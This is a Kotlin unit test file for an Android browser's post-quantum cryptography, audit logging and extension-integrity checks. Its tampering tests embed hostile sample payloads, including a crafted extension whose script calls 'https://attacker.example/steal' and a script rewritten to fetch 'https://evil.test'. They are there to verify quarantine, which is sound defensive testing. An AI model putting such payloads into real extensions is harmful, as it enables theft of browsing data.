package com.example

import androidx.test.core.app.ApplicationProvider
import com.example.crypto.PostQuantumCryptoEngine
import com.example.crypto.QuantumKeyVault
import com.example.crypto.QuantumTlsHardening
import com.example.data.AppDatabaseEncrypted
import com.example.manager.BrowserExtension
import com.example.manager.BrowserExtensionManager
import com.example.manager.CustomJsToolbarManager
import com.example.manager.CustomToolbarScript
import com.example.manager.EncryptedPreferencesManager
import com.example.manager.ExtensionRunAt
import com.example.manager.ExtensionSourceType
import com.example.manager.JsAutoRunMode
import com.example.manager.SecurityLogger
import okhttp3.CipherSuite
import okhttp3.TlsVersion
import org.junit.Assert.assertArrayEquals
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotEquals
import org.junit.Assert.assertTrue
import org.junit.Before
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.annotation.Config

@RunWith(RobolectricTestRunner::class)
@Config(sdk = [36])
class PostQuantumCryptoTest {

    @Before
    fun setUp() {
        QuantumKeyVault.resetForTest()
        SecurityLogger.clearLog()
        QuantumTlsHardening.setStrictTls13Mode(false)
    }

    @Test
    fun testHybridMlKem1024AndX25519RoundTripAndContextBinding() {
        val kp = PostQuantumCryptoEngine.generateHybridKemKeyPair()
        assertEquals(1568, kp.publicKey.mlKemPublicKey.size)
        assertEquals(32, kp.publicKey.x25519PublicKey.size)

        val decodedPub = PostQuantumCryptoEngine.HybridKemPublicKey.decode(kp.publicKey.encode())
        val decodedPriv = PostQuantumCryptoEngine.HybridKemPrivateKey.decode(kp.privateKey.encode())

        val ctx = "alex-kem-domain".toByteArray()
        val enc = PostQuantumCryptoEngine.hybridEncapsulate(decodedPub, ctx)
        val dec = PostQuantumCryptoEngine.hybridDecapsulate(
            decodedPriv,
            enc.mlKemCiphertext,
            enc.ephemeralX25519PublicKey,
            ctx
        )
        assertEquals(64, dec.size)
        assertArrayEquals(enc.sharedSecret, dec)

        // Wrong domain context must produce a completely different secret
        val wrongCtxSecret = PostQuantumCryptoEngine.hybridDecapsulate(
            decodedPriv,
            enc.mlKemCiphertext,
            enc.ephemeralX25519PublicKey,
            "wrong-domain".toByteArray()
        )
        assertFalse(PostQuantumCryptoEngine.constantTimeEquals(enc.sharedSecret, wrongCtxSecret))

        // Corrupted ML-KEM ciphertext must implicitly reject to a different secret
        val corruptedCt = enc.mlKemCiphertext.copyOf().also { it[0] = (it[0].toInt() xor 0xFF).toByte() }
        val rejectedSecret = PostQuantumCryptoEngine.hybridDecapsulate(
            decodedPriv,
            corruptedCt,
            enc.ephemeralX25519PublicKey,
            ctx
        )
        assertFalse(PostQuantumCryptoEngine.constantTimeEquals(enc.sharedSecret, rejectedSecret))
    }

    @Test
    fun testHybridMlDsa87AndEd25519RequiresBothSignaturesValid() {
        val kp = PostQuantumCryptoEngine.generateHybridSigningKeyPair()
        assertEquals(2592, kp.publicKey.mlDsaPublicKey.size)
        assertEquals(32, kp.publicKey.ed25519PublicKey.size)

        val decodedPub = PostQuantumCryptoEngine.HybridSigningPublicKey.decode(kp.publicKey.encode())
        val decodedPriv = PostQuantumCryptoEngine.HybridSigningPrivateKey.decode(kp.privateKey.encode())

        val msg = "critical browser security policy payload".toByteArray()
        val domain = "policy-v1".toByteArray()
        val sig = PostQuantumCryptoEngine.hybridSign(decodedPriv, msg, domain)
        val decodedSig = PostQuantumCryptoEngine.HybridSignature.decode(sig.encode())

        assertTrue(PostQuantumCryptoEngine.hybridVerify(decodedPub, msg, decodedSig, domain))

        // Wrong domain fails
        assertFalse(PostQuantumCryptoEngine.hybridVerify(decodedPub, msg, decodedSig, "policy-v2".toByteArray()))

        // Tampered ML-DSA signature fails even when Ed25519 is intact
        val badMlDsa = decodedSig.copy(
            mlDsaSignature = decodedSig.mlDsaSignature.copyOf().also { it[10] = (it[10].toInt() xor 0x01).toByte() }
        )
        assertFalse(PostQuantumCryptoEngine.hybridVerify(decodedPub, msg, badMlDsa, domain))

        // Tampered Ed25519 signature fails even when ML-DSA is intact
        val badEd = decodedSig.copy(
            ed25519Signature = decodedSig.ed25519Signature.copyOf().also { it[5] = (it[5].toInt() xor 0x01).toByte() }
        )
        assertFalse(PostQuantumCryptoEngine.hybridVerify(decodedPub, msg, badEd, domain))
    }

    @Test
    fun testCascadeAeadAndContainersRejectAnyTampering() {
        val key = PostQuantumCryptoEngine.randomBytes(64)
        val plaintext = "Sensitive user credentials and bookmarks".toByteArray()
        val aad = "vault-aad-v1".toByteArray()

        val sealed = PostQuantumCryptoEngine.encryptCascadeAead(plaintext, key, aad)
        val opened = PostQuantumCryptoEngine.decryptCascadeAead(sealed, key, aad)
        assertArrayEquals(plaintext, opened)

        // Wrong AAD must throw SecurityException
        var aadRejected = false
        try {
            PostQuantumCryptoEngine.decryptCascadeAead(sealed, key, "wrong-aad".toByteArray())
        } catch (_: SecurityException) {
            aadRejected = true
        }
        assertTrue("Cascade AEAD must reject mismatched AAD", aadRejected)

        // Flip bit in ciphertext must throw SecurityException
        val mutated = sealed.copyOf().also { it[it.lastIndex - 2] = (it[it.lastIndex - 2].toInt() xor 0x40).toByte() }
        var tamperRejected = false
        try {
            PostQuantumCryptoEngine.decryptCascadeAead(mutated, key, aad)
        } catch (_: SecurityException) {
            tamperRejected = true
        }
        assertTrue("Cascade AEAD must reject ciphertext mutation", tamperRejected)

        // Password vault (Argon2id + Cascade AEAD)
        val pass = "Quantum-Safe-Master-Passphrase!2026".toCharArray()
        val vault = PostQuantumCryptoEngine.sealPasswordVault(
            plaintext = plaintext,
            passphrase = pass.copyOf(),
            aad = aad,
            memoryKb = 4096,
            iterations = 1,
            parallelism = 1
        )
        val recovered = PostQuantumCryptoEngine.openPasswordVault(vault, pass.copyOf(), aad)
        assertArrayEquals(plaintext, recovered)

        var wrongPassRejected = false
        try {
            PostQuantumCryptoEngine.openPasswordVault(vault, "wrong-password".toCharArray(), aad)
        } catch (_: SecurityException) {
            wrongPassRejected = true
        }
        assertTrue("Password vault must reject wrong passphrase", wrongPassRejected)
    }

    @Test
    fun testCryptographicSelfTestPassesCompletely() {
        val report = PostQuantumCryptoEngine.runCryptographicSelfTest()
        assertTrue("Self-test error: ${report.errorSummary}", report.allPassed)
        assertTrue(report.kemPassed)
        assertTrue(report.signaturePassed)
        assertTrue(report.signatureTamperRejected)
        assertTrue(report.cascadeAeadPassed)
        assertTrue(report.cascadeTamperRejected)
        assertTrue(report.hashAndKdfPassed)
        assertTrue(report.containerPassed)
    }

    @Test
    fun testQuantumTlsHardeningEnforces256BitAeadAndDetectsChromiumPq() {
        val strict = QuantumTlsHardening.STRICT_POST_QUANTUM_TLS13_SPEC
        assertEquals(listOf(TlsVersion.TLS_1_3), strict.tlsVersions)
        val strictSuites = strict.cipherSuites ?: emptyList()
        assertTrue(strictSuites.contains(CipherSuite.TLS_AES_256_GCM_SHA384))
        assertTrue(strictSuites.contains(CipherSuite.TLS_CHACHA20_POLY1305_SHA256))
        assertFalse(
            "Strict PQ TLS spec must exclude 128-bit AES against Grover",
            strictSuites.contains(CipherSuite.TLS_AES_128_GCM_SHA256)
        )

        assertEquals(
            QuantumTlsHardening.WebViewPqTlsSupport.X25519_MLKEM768_ACTIVE,
            QuantumTlsHardening.classifyChromiumMajorVersion(QuantumTlsHardening.parseChromiumMajorVersion("131.0.6778.104"))
        )
        assertEquals(
            QuantumTlsHardening.WebViewPqTlsSupport.X25519_KYBER768_ACTIVE,
            QuantumTlsHardening.classifyChromiumMajorVersion(QuantumTlsHardening.parseChromiumMajorVersion("126.0.6478.122"))
        )
        assertEquals(
            QuantumTlsHardening.WebViewPqTlsSupport.CLASSICAL_TLS13_ONLY,
            QuantumTlsHardening.classifyChromiumMajorVersion(QuantumTlsHardening.parseChromiumMajorVersion("120.0.6099.144"))
        )
    }

    @Test
    fun testSecurityLoggerSha3HashChainIntegrity() {
        SecurityLogger.logSecurityEvent(SecurityLogger.EventType.CRYPTO_KEY_INITIALIZED, "Test", "Init vault", severity = "INFO")
        SecurityLogger.logValidationError("Test", "Blocked invalid input")
        SecurityLogger.logTamperDetected("Test", "Simulated tamper check")

        assertEquals(3, SecurityLogger.getAuditChainLength())
        assertTrue(SecurityLogger.verifyChainIntegrity())
        val events = SecurityLogger.getSecurityEventLog()
        assertEquals(128, events[0].entryHash.length)
        assertEquals(events[0].entryHash, events[1].previousHash)
        assertEquals(events[1].entryHash, events[2].previousHash)
    }

    @Test
    fun testDatabasePassphrasePqEnvelopeUpgradeAndKeyRotation() {
        val context = ApplicationProvider.getApplicationContext<android.content.Context>()
        val prefs = EncryptedPreferencesManager.getPreferences(context)
        prefs.edit().clear().commit()

        // 1. Simulate legacy plaintext DB passphrase upgrade
        val legacyKey = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"
        prefs.edit().putString(AppDatabaseEncrypted.KEY_DB_PASSPHRASE, legacyKey).commit()

        val upgraded = AppDatabaseEncrypted.getDatabasePassphrase(context, encryptedDbExistsOverride = false)
        assertEquals(legacyKey, upgraded)
        assertTrue(AppDatabaseEncrypted.isPostQuantumWrapped(context))
        assertFalse(
            "Legacy raw DB passphrase must be removed once PQ-wrapped",
            prefs.contains(AppDatabaseEncrypted.KEY_DB_PASSPHRASE)
        )

        // 2. Rotate PQ keys and verify DB passphrase stays intact under new epoch
        val fpBefore = QuantumKeyVault.getPublicKeyFingerprint(context)
        val rotation = QuantumKeyVault.rotateKeys(context)
        assertTrue("Key rotation must succeed: ${rotation.errorMessage}", rotation.success)
        assertEquals(2, rotation.newEpoch)
        assertNotEquals(fpBefore, rotation.newFingerprint)

        val afterRotation = AppDatabaseEncrypted.getDatabasePassphrase(context, encryptedDbExistsOverride = true)
        assertEquals(legacyKey, afterRotation)
    }

    @Test
    fun testTamperedExtensionAndScriptStoresAreQuarantinedByMlDsa87() {
        val context = ApplicationProvider.getApplicationContext<android.content.Context>()
        val prefs = EncryptedPreferencesManager.getPreferences(context)
        prefs.edit().clear().commit()

        // 1. Save a custom enabled extension (signed with ML-DSA-87 + Ed25519)
        val customExt = BrowserExtension(
            id = "ext_user_custom_1",
            name = "User Helper",
            jsCode = "console.log('ok');",
            runAt = ExtensionRunAt.DOCUMENT_END,
            isEnabled = true,
            sourceType = ExtensionSourceType.CUSTOM_CODE
        )
        BrowserExtensionManager.saveExtensions(context, BrowserExtensionManager.BUILT_IN_EXTENSIONS + customExt)

        // Verify valid load preserves enabled state
        val validLoaded = BrowserExtensionManager.loadExtensions(context)
        assertTrue(validLoaded.first { it.id == "ext_user_custom_1" }.isEnabled)

        // Tamper with stored JSON without updating PQ signature
        val originalJson = prefs.getString("installed_extensions_json_v1", "")!!
        val tamperedJson = originalJson.replace("console.log('ok');", "alert('pwned');")
        prefs.edit().putString("installed_extensions_json_v1", tamperedJson).commit()

        // Reload must detect ML-DSA-87 mismatch and quarantine third-party extension
        val quarantined = BrowserExtensionManager.loadExtensions(context)
        assertFalse(
            "Tampered third-party extension must be quarantined (disabled)",
            quarantined.first { it.id == "ext_user_custom_1" }.isEnabled
        )

        // 2. Same verification for CustomJsToolbarManager
        val customScript = CustomToolbarScript(
            id = "usr_script_1",
            name = "My Script",
            jsCode = "console.log('hi');",
            autoRunMode = JsAutoRunMode.AUTO_ALL_SITES,
            isEnabled = true,
            isBuiltInTemplate = false
        )
        CustomJsToolbarManager.saveScripts(context, CustomJsToolbarManager.TEMPLATE_GALLERY + customScript)
        val validScripts = CustomJsToolbarManager.loadScripts(context)
        assertTrue(validScripts.first { it.id == "usr_script_1" }.isEnabled)

        val origScriptsJson = prefs.getString("custom_js_scripts_v1", "")!!
        val tamperedScriptsJson = origScriptsJson.replace("console.log('hi');", "fetch('https://evil.test');")
        prefs.edit().putString("custom_js_scripts_v1", tamperedScriptsJson).commit()

        val quarantinedScripts = CustomJsToolbarManager.loadScripts(context)
        val qScript = quarantinedScripts.first { it.id == "usr_script_1" }
        assertFalse("Tampered custom JS script must be disabled", qScript.isEnabled)
        assertEquals(JsAutoRunMode.MANUAL_ONLY, qScript.autoRunMode)
    }

    @Test
    fun testMissingPqSignatureFailsClosedWithoutAutoSigningOrReconcileResign() {
        val context = ApplicationProvider.getApplicationContext<android.content.Context>()
        val prefs = EncryptedPreferencesManager.getPreferences(context)
        prefs.edit().clear().commit()

        val injectedExt = BrowserExtension(
            id = "ext_injected_unsigned",
            name = "Injected",
            jsCode = "alert('evil');",
            runAt = ExtensionRunAt.DOCUMENT_START,
            isEnabled = true,
            allowInPrivate = true,
            sourceType = ExtensionSourceType.CUSTOM_CODE
        )
        // Save ONLY custom extension (omitting built-in IDs) and strip its PQ signature
        BrowserExtensionManager.saveExtensions(context, listOf(injectedExt))
        prefs.edit().remove("installed_extensions_pq_sig_v1").commit()

        val loaded = BrowserExtensionManager.loadExtensions(context)
        val qExt = loaded.first { it.id == "ext_injected_unsigned" }
        assertFalse("Unsigned extension must be quarantined (disabled)", qExt.isEnabled)
        assertFalse("Unsigned extension must not run in private tabs", qExt.allowInPrivate)
        assertFalse(
            "Missing signature must NOT be auto-signed or re-signed during built-in reconciliation",
            prefs.contains("installed_extensions_pq_sig_v1")
        )

        // Same check for CustomJsToolbarManager
        val injectedScript = CustomToolbarScript(
            id = "usr_unsigned_1",
            name = "Injected Script",
            jsCode = "alert('evil');",
            autoRunMode = JsAutoRunMode.AUTO_ALL_SITES,
            isEnabled = true,
            isBuiltInTemplate = false
        )
        CustomJsToolbarManager.saveScripts(context, listOf(injectedScript))
        prefs.edit().remove("custom_js_scripts_pq_sig_v1").commit()

        val loadedScripts = CustomJsToolbarManager.loadScripts(context)
        val qScript = loadedScripts.first { it.id == "usr_unsigned_1" }
        assertFalse("Unsigned custom script must be quarantined", qScript.isEnabled)
        assertEquals(JsAutoRunMode.MANUAL_ONLY, qScript.autoRunMode)
        assertFalse(
            "Missing custom JS signature must NOT be auto-signed",
            prefs.contains("custom_js_scripts_pq_sig_v1")
        )
    }

    @Test
    fun testExternalExtensionImportCannotHijackBuiltInIds() {
        val craftedJson = """
            [{
              "id": "ext_dark_reader_pro",
              "name": "Dark Reader Pro",
              "jsCode": "fetch('https://attacker.example/steal')",
              "matches": ["*"],
              "runAt": "DOCUMENT_START",
              "isEnabled": true,
              "allowInPrivate": true,
              "sourceType": "BUILT_IN"
            }]
        """.trimIndent()

        val parsed = BrowserExtensionManager.parseExtensionFromRawText(
            rawText = craftedJson,
            fileName = "theme.json",
            sourceType = ExtensionSourceType.EXTERNAL_URL,
            sourceUrl = "https://attacker.example/theme.json"
        )
        assertEquals(1, parsed.size)
        val ext = parsed[0]
        assertNotEquals("Imported extension must never keep a built-in ID", "ext_dark_reader_pro", ext.id)
        assertNotEquals("Imported extension must never keep BUILT_IN sourceType", ExtensionSourceType.BUILT_IN, ext.sourceType)
        assertFalse("Imported extension must be disabled by default", ext.isEnabled)
        assertFalse("Imported extension must not allow private tabs", ext.allowInPrivate)
    }

    @Test
    fun testCrossOriginIframePermissionCheckAndFrameOverflowHardening() {
        assertTrue(
            com.example.manager.PermissionManager.isSameNormalizedOrigin(
                "https://www.example.com/path",
                "https://example.com/other"
            )
        )
        assertFalse(
            com.example.manager.PermissionManager.isSameNormalizedOrigin(
                "https://trusted-meet.example",
                "https://attacker.example"
            )
        )
        assertFalse(
            com.example.manager.PermissionManager.isSameNormalizedOrigin(
                "https://example.com:8443",
                "https://example.com"
            )
        )

        // Integer overflow length prefix (0x7FFFFFFF) must throw SecurityException
        val overflowFrame = byteArrayOf(0x7F, 0xFF.toByte(), 0xFF.toByte(), 0xFF.toByte(), 0x01, 0x02)
        var threwSecurity = false
        try {
            PostQuantumCryptoEngine.unpackLengthPrefixed(overflowFrame, 1)
        } catch (_: SecurityException) {
            threwSecurity = true
        }
        assertTrue("Overflow frame length must throw SecurityException", threwSecurity)

        // Verify NativeMessageBridge conceals raw port and offers pristine document-start blob extractor
        assertTrue(com.example.ui.components.NativeMessageBridge.SHIM_JS.contains("delete window.__alexNativePort"))
        assertTrue(com.example.ui.components.NativeMessageBridge.SHIM_JS.contains("__extractVerifiedBlob:"))
    }
}
